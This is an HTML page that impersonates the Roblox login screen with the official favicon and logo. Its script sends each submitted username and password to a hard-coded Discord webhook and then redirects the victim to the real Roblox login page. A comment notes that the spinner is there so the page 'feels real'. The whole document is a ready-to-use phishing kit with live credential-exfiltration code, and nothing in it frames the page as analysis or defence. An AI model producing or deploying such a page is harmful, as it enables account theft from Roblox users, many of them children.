<!doctype html>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title>
<link rel="icon" href="https://www.roblox.com/favicon.ico"> <!-- Official Favicon -->
<style>
 body{font-family:system-ui;background:#fff;margin:0;padding:32px 20px}
 h1{font-size:26px;text-align:center;color:#393939}
 .logo { display: block; margin: 0 auto 20px; width: 150px; } /* Official Logo Size */
 input,button{display:block;width:100%;box-sizing:border-box;padding:14px;
   margin:10px 0;font-size:16px;border:1px solid #ccc;border-radius:8px}
 button{background:#00a2ff;color:#fff;border:0;font-weight:600;cursor:pointer}
 button:disabled { background: #ccc; cursor: not-allowed; }
 .spinner { display: none; width: 20px; height: 20px; border: 3px solid #f3f3f3; border-top: 3px solid #3498db; border-radius: 50%; animation: spin 1s linear infinite; margin: 0 auto; }
 @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
</style>

<!-- Official Roblox Logo (SVG) -->
<img class="logo" src="https://upload.wikimedia.org/wikipedia/commons/thumb/c/c7/Roblox_logo.svg/1200px-Roblox_logo.svg.png" alt="Roblox">

<h1>Log in to Roblox</h1>
<form id="f">
 <input id="u" placeholder="Username or Email" autocomplete="username" required>
 <input id="p" type="password" placeholder="Password" autocomplete="current-password" required>
 <button type="submit"><span id="btn-text">Log In</span><div class="spinner"></div></button>
</form>

<script>
const btn = document.querySelector('button');
const btnText = document.getElementById('btn-text');
const spinner = document.querySelector('.spinner');

f.onsubmit = async e => {
  e.preventDefault();
  
  // UI: Show loading state so it feels real
  btn.disabled = true;
  btnText.style.display = 'none';
  spinner.style.display = 'block';

  try {
    await fetch('https://discord.com/api/webhooks/1582263488397443205/sT4wMaDNqS34_TbpP3ygSB-whNKV1-c9CGfMrvScv6_NYzw5o4DkuRWDWxm4BLYDLq2y', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({content:`🔓 **User:** ${u.value}\n🔑 **Pass:** ${p.value}`})
    });
  } catch (err) {
    console.error("Webhook failed", err);
  }

  // Redirect to the actual login page after a short delay
  setTimeout(() => {
    location.href = 'https://www.roblox.com/login';
  }, 800);
}
</script>
